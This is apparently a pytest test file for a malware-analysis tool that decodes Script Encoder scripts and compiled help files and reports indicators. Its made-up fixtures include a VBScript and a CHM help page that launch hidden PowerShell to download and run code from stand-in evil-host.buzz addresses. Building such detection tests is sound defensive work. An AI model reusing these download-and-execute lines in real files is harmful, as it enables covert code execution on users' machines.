"""Scripts of the Script Encoder and compiled help files. All samples are made up."""
import random
import pytest
from docbuild import zipped
from packbuild import chm as build, encode
from slk import chm, encoded, filetype as ft, pipeline, script_x

VBS = 'Dim a\r\nSet a = CreateObject("WScript.Shell")\r\na.Run "powershell -w hidden -c iex (New-Object Net.WebClient).DownloadString(\'http://files.evil-host.buzz/a.txt\')", 0\r\n'
PAGE = '''<html><body><OBJECT id=x classid="clsid:adb880a6-d8ff-11cf-9377-00aa003b7a11" width=1 height=1><PARAM name="Command" value="ShortCut"><PARAM name="Button" value="Bitmap::shortcut">
<PARAM name="Item1" value=",cmd.exe,/c powershell -w hidden -c iex (New-Object Net.WebClient).DownloadString('http://help.evil-host.buzz/x')"></OBJECT><SCRIPT>x.Click();</SCRIPT></body></html>'''

def test_every_character_comes_back():
    s = ''.join(map(chr, [9, 10, 13, *range(32, 127)])) * 5 + '測試é'; (a, b, got, at, good), = encoded.blocks('xx' + encode(s) + 'yy'); assert got == s and good and a == 2 and b == len(encode(s)) + 2

@pytest.mark.parametrize('name, text, fmt', [('a.vbe', VBS, ft.VBS), ('a.jse', 'var s = new ActiveXObject("WScript.Shell"); s.Run("cmd /c x", 0);', ft.JS), ('noname', VBS, ft.VBS), ('noname', 'var s = new ActiveXObject("WScript.Shell");', ft.JS)])
def test_kind(name, text, fmt): assert ft.identify(encode(text).encode(), name) == fmt == ft.identify(encode(text).encode('utf-16'), name)

@pytest.mark.parametrize('enc, width, start', [('latin-1', 1, 0), ('utf-16', 2, 2)])
def test_encoded_script(enc, width, start):
    raw = encode(VBS).encode(enc); r = script_x.analyze(raw, ft.VBS); u, = [i for i in r['iocs'] if i['kind'] == 'url']
    assert u['value'] == 'http://files.evil-host.buzz/a.txt' and u['how'] == 'decoded' and VBS in r['text']; what = {f['what'] for f in r['findings']}
    assert {'downloads something and runs it', 'stored with the Script Encoder, which hides the source'} <= what
    k = (u['offset'] - start) // width; whole = encode(VBS); plain = encoded.blocks(whole[:12] + whole[12:])[0]; i = VBS.index('http://'); assert k == max(p + i - o for o, p in plain[3] if o <= i)       # the place in the file, not in the decoded text

def test_encoded_block_in_a_page():
    raw = f'<html><hta:application/><script language="VBScript.Encode">{encode(VBS)}</script></html>'.encode(); r = script_x.analyze(raw, ft.identify(raw, 'a.hta')); assert any(i['value'].startswith('http://files.evil') for i in r['iocs'])

def test_damaged_block():
    raw = encode(VBS); r = script_x.analyze((raw[:90] + 'Q' + raw[91:]).encode(), ft.VBS); assert any('checksum' in f['seen'] for f in r['findings']); assert script_x.analyze(raw[:200].encode(), ft.VBS)['text']
    rnd = random.Random(2)
    for _ in range(300): b = bytearray(raw.encode()); b[rnd.randrange(len(b))] = rnd.randrange(256); script_x.analyze(bytes(b), ft.VBS)

def made(stored=()):
    rnd = random.Random(1); big = bytes(rnd.choice(b'abcdef \0\1\xff') for _ in range(70000))
    return {'/start.htm': PAGE.encode(), '/fine.html': b'<html><body>hello</body></html>', '/data.bin': big, '/#SYSTEM': b'x' * 40, '/run.exe': b'MZ' + bytes(600), **{f'/topic{i:04}.html': b'<html>topic %d</html>' % i for i in range(300)}}, stored

@pytest.mark.parametrize('stored', [(), ('/start.htm', '/run.exe')])
def test_help_file(stored):
    fs, _ = made(); raw = build(fs, stored); assert ft.identify(raw, 'a.chm') == ft.CHM; names = {n: (s, o, k) for n, s, o, k in chm.files(raw)}; assert set(fs) <= set(names)
    c = chm.Content(raw, chm.files(raw)); assert all(names[n][0] == 0 or c.read(*names[n][1:]) == d for n, d in fs.items())
    r = chm.analyze(raw); got = {x['name']: x for x in r['children']}; assert set(got) == {'start.htm', 'data.bin', 'run.exe'} and all(x['data'] == fs['/' + n] for n, x in got.items())
    assert any(f['what'] == 'help page starts a program' and 'powershell' in f['seen'] for f in r['findings']) and any(i['value'] == 'http://help.evil-host.buzz/x' for i in r['iocs'])
    if stored: assert raw[got['run.exe']['offset']:].startswith(b'MZ')

def test_in_a_case(tmp_path):
    p = tmp_path / 'a.zip'; p.write_bytes(zipped({'help.chm': build(made()[0]), 'x.vbe': encode(VBS)})); res = pipeline.run_case(str(p), str(tmp_path / 'o')); got = {r['file']: r for r in res['files']}
    assert got['help.chm']['suspicion']['level'] == got['x.vbe']['suspicion']['level'] == 'high' and not any('NOT OPENED' in f for r in res['files'] for f in r['flags'])

def test_damaged_help_file():
    raw = build(made()[0]); rnd = random.Random(3)
    for _ in range(400):
        b = bytearray(raw); k = rnd.choice((200, 9000, len(b)))
        for _ in range(3): b[rnd.randrange(k)] = rnd.choice((0, 255, rnd.randrange(256)))
        try: chm.analyze(bytes(b))
        except ValueError: pass
